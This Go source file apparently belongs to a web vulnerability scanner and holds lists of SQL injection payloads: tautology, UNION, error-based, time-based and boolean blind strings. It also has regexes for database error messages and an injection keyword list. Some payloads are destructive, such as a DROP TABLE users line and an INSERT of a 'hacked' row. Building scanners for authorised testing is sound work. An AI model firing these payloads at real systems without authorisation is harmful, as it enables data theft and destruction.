// Package config: sql.go SQL 注入 Payload 列表。
package config

// SQLInjectionPayloads SQL 注入测试 Payload
var SQLInjectionPayloads = []string{
	"'",
	"\"",
	"' OR '1'='1",
	"' OR '1'='1' --",
	"' OR '1'='1' /*",
	"\" OR \"1\"=\"1",
	"' OR 1=1#",
	"' OR 1=1--",
	"1' OR '1'='1",
	"1 OR 1=1",
	"admin'--",
	"admin'#",
	"' UNION SELECT NULL--",
	"' UNION SELECT NULL,NULL--",
	"' UNION SELECT NULL,NULL,NULL--",
	"'; DROP TABLE users--",
	"'; INSERT INTO users VALUES('hacked','hacked')--",
	"1; SELECT 1--",
}

// SQLErrorBasedPayloads 基于错误的 SQL 注入 Payload
var SQLErrorBasedPayloads = []string{
	"'",
	"\\",
	"'%'",
	"')",
	"' AND extractvalue(1, concat(0x7e, version()))--",
	"' AND updatexml(1, concat(0x7e, version()), 1)--",
	"' AND (SELECT 1 FROM (SELECT count(*),concat(version(),0x7e,floor(rand(0)*2))x FROM information_schema.columns GROUP BY x)a)--",
}

// SQLTimeBasedPayloads 基于时间的盲注 Payload
var SQLTimeBasedPayloads = []string{
	"' AND SLEEP(5)--",
	"' AND SLEEP(5)='",
	"'; WAITFOR DELAY '0:0:5'--",
	"' AND IF(1=1, SLEEP(5), 0)--",
	"' AND BENCHMARK(5000000, MD5('test'))--",
	"1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
}

// SQLBooleanPayloads 基于布尔的盲注 Payload
var SQLBooleanPayloads = []struct {
	True  string
	False string
}{
	{"1 AND 1=1", "1 AND 1=2"},
	{"1' AND '1'='1", "1' AND '1'='2"},
	{"1) AND (1=1", "1) AND (1=2"},
	{"1\" AND \"1\"=\"1", "1\" AND \"1\"=\"2"},
}

// SQLErrorPatterns SQL 错误特征正则
var SQLErrorPatterns = []string{
	`SQL syntax.*MySQL`,
	`Warning.*mysql_`,
	`MySQLSyntaxErrorException`,
	`valid MySQL result`,
	`check the manual that corresponds to your (MySQL|MariaDB) server version`,
	`PostgreSQL.*ERROR`,
	`Warning.*pg_`,
	`valid PostgreSQL result`,
	`Npgsql\.`,
	`Driver.* SQL-`,
	`OLE DB.* SQL Server`,
	`\bSQL Server[^&<]+Driver`,
	`\[SQL Server\]`,
	`Unclosed quotation mark after the character string`,
	`Microsoft OLE DB Provider for ODBC Drivers error`,
	`ORA-\d{5}`,
	`Oracle error`,
	`Oracle.*Driver`,
	`Warning.*oci_`,
	`Warning.*ora_`,
	`SQLite3?::query`,
	`SQLite/JDBCDriver`,
	`SQLite\.Exception`,
	`Microsoft.*ODBC.*SQL Server`,
	`ODBC SQL Server Driver`,
	`SQLServer JDBC Driver`,
	`macromedia\.jdbc\.sqlserver`,
	`System\.Data\.SqlClient\.SqlException`,
	`Unclosed quotation mark after the character string`,
	`SQLite3::query`,
	`PG::SyntaxError:`,
}

// SQLInjectionKeywords SQL 注入关键字（用于检测点判断）
var SQLInjectionKeywords = []string{
	"union", "select", "insert", "update", "delete", "drop",
	"sleep", "benchmark", "waitfor", "delay", "extractvalue",
	"updatexml", "floor", "rand", "concat", "group by",
	"information_schema", "mysql.", "pg_", "sysobjects",
}
